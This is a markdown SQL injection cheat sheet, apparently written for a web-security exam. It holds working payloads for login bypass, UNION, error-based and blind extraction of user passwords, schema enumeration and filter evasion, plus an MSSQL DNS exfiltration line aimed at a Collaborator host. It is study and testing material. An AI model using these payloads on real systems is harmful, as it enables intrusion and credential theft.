# SQL Injection

[← Back to index](../README.md) · Stage 1 (creds) / Stage 2 (admin hash) / Stage 3 (file read)

The exam's workhorse. The method is always the same ladder — each rung gated by what the one below it told you.

> **The one rule:** **Confirm** → **classify** (in-band / error / blind) → **fingerprint** the DBMS → **extract** with that database's syntax. Fingerprint *before* you extract, or you'll fire MySQL syntax at an Oracle box.

## Decision tree

```mermaid
flowchart TD
  A["Inject a single quote, diff vs baseline"] --> B{"What changed?"}
  B -->|error or 500| ERR["Error-based route"]
  B -->|content differs| INB["In-band possible"]
  B -->|nothing visible| BLIND["Blind route"]
  INB --> U{"Can you UNION?"}
  U -->|yes| UNION["UNION extract"]
  U -->|no but errors leak data| VE["Visible error extraction"]
  BLIND --> C{"Any differential?"}
  C -->|content true/false| BOOL["Boolean blind"]
  C -->|only timing| TIME["Time-based blind"]
  C -->|none| OAST["Out-of-band to Collaborator"]
  UNION --> FP["Fingerprint DBMS, then extract"]
```

## 1. Confirm & classify

Baseline a clean request first (status + length + body), then diff.

```sql
'                 -- break it
''                -- balance it (back to baseline = confirmed)
' AND '1'='1      -- true
' AND '1'='2      -- false  (different responses = boolean oracle)
```

- **In-band** (results render) → UNION. **Error** (DB errors shown) → error-based. **Blind** → boolean / time / OAST.

## 2. Authentication bypass (login context)

```sql
administrator'--        -- MySQL needs a space: '-- 
administrator'#
' OR 1=1 LIMIT 1--
```
If the app re-verifies a password hash after fetching the row, bypass fails → pivot to UNION extraction.

## 3. UNION extraction

```sql
-- 3a. column count
' ORDER BY 1--            -- increment until error
' UNION SELECT NULL,NULL---- until no error
-- 3b. find a text column
' UNION SELECT 'claudeSQLi',NULL--
-- 3c. extract (concatenate for a single column)
' UNION SELECT username, password FROM users--
' UNION SELECT NULL, username||'~'||password FROM users--   -- Oracle/PG
' UNION SELECT NULL, CONCAT(username,'~',password) FROM users-- -- MySQL
```

## 4. Fingerprint the DBMS

| Trait | Oracle | MySQL | MSSQL | PostgreSQL |
|---|---|---|---|---|
| version | `SELECT banner FROM v$version` | `@@version` | `@@version` | `version()` |
| needs FROM | `FROM dual` always | no | no | no |
| concat | `\|\|` | `CONCAT()` | `+` | `\|\|` |
| time delay | `dbms_pipe.receive_message(('a'),10)` | `SLEEP(10)` | `WAITFOR DELAY '0:0:10'` | `pg_sleep(10)` |
| comment | `--` | `-- ` / `#` | `--` | `--` |

## 5. Error-based extraction

```sql
-- generic / Postgres
' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
-- MySQL
' AND extractvalue(1,concat(0x7e,(SELECT password FROM users LIMIT 1)))--
```

## 6. Blind extraction

```sql
-- boolean (binary-search each char)
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a'--
-- time-based
'||(SELECT CASE WHEN (SUBSTRING(password,1,1)='a') THEN pg_sleep(5) ELSE pg_sleep(0) END
    FROM users WHERE username='administrator')--
-- OOB (MSSQL DNS exfil)
'; exec master..xp_dirtree '//'+(SELECT TOP 1 password FROM users)+'.COLLAB/a'--
```

## 7. Reading the schema

```sql
-- non-Oracle
' UNION SELECT table_name,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--
-- Oracle
' UNION SELECT table_name,NULL FROM all_tables--
' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS'--
```

> **SQLMap** is allowed — point it at a saved request (`-r req.txt`) for the grind of blind extraction. But know the manual path: the exam can present a filter/context SQLMap stumbles on.

## Troubleshooting

- **No baseline** → you can't read a differential; capture a clean request first.
- **Wrong DBMS syntax** → fingerprint before extracting (Oracle needs `FROM dual`).
- **UNION column mismatch** → re-check count and that your column holds strings.
- **Comment style** → MySQL `--` needs a trailing space; try `#` or `-- -`.
- **Filtered keywords** → inline comments `UN/**/ION`, case, or XML-encoding (a known exam bypass).
- **Timing noisy** → use a 10s+ delay and repeat.
